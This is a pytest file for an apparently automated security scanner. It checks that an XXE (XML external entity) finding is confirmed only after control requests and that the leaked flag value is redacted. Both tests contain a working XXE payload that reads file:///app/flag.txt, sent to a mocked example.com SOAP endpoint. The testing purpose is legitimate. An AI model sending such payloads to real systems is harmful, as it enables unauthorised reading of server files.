"""Created: 2026-09-24 18:23 KST.

Purpose: Check that file XXE is confirmed only after positive, literal, and missing-file comparisons.
Inputs: Synthetic XML request/response triplets.
Outputs: A confirmed observation with response metadata but no secret value.
Dependencies: SAGE XXE causal checker and HTTP runner.
"""

from __future__ import annotations

from sage.execution.xxe_causal import confirm_file_entity
from sage.execution.http_runner import HTTPRunner


class Response:
    def __init__(self, text: str, status_code: int = 200):
        self.text = text
        self.status_code = status_code


def test_file_xxe_requires_both_controls_and_redacts_secret():
    xml = '<!DOCTYPE r [<!ENTITY x SYSTEM "file:///app/flag.txt">]><r>&x;</r>'
    sent = []

    def send(body):
        sent.append(body)
        return Response("<r>ordinary</r>" if len(sent) == 1 else "<error>missing file</error>")

    finding = confirm_file_entity(xml, Response("<r>flag{proof}</r>"), send)
    assert finding["value"] == "XXE" and finding["status"] == "confirmed"
    assert "flag{proof}" not in str(finding)
    assert "<!DOCTYPE" not in sent[0]
    assert "__sage_missing_" in sent[1]
    assert confirm_file_entity(xml, Response("<r>flag{proof}</r>"), lambda _: Response("flag{proof}")) is None


def test_http_runner_records_causal_xxe_after_flag_response(monkeypatch):
    runner = HTTPRunner()
    xml = '<!DOCTYPE r [<!ENTITY x SYSTEM "file:///app/flag.txt">]><r>&x;</r>'
    sent = []

    def fake_request(session, **kwargs):
        sent.append(kwargs["data"])
        body = "<r>flag{proof}</r>" if len(sent) == 1 else "<r>ordinary</r>"
        response = Response(body)
        response.url = kwargs["url"]
        response.headers = {"Content-Type": "application/xml"}
        response.cookies = []
        return response, None

    monkeypatch.setattr(runner, "_request_with_scope", fake_request)
    result = runner.run(
        {
            "tool": "http_request", "target": "http://example.com/soap_service",
            "signal_packs": ["ctf_wargame"],
            "params": {
                "method": "POST", "url": "http://example.com/soap_service", "data": xml,
                "headers": {"Content-Type": "application/xml"},
            },
        },
        {"runners": {"builtin": {"kind": "http_request"}}},
    )
    assert len(sent) == 3
    assert any(item.get("type") == "diff_finding" and item.get("value") == "XXE" for item in result["observations"])
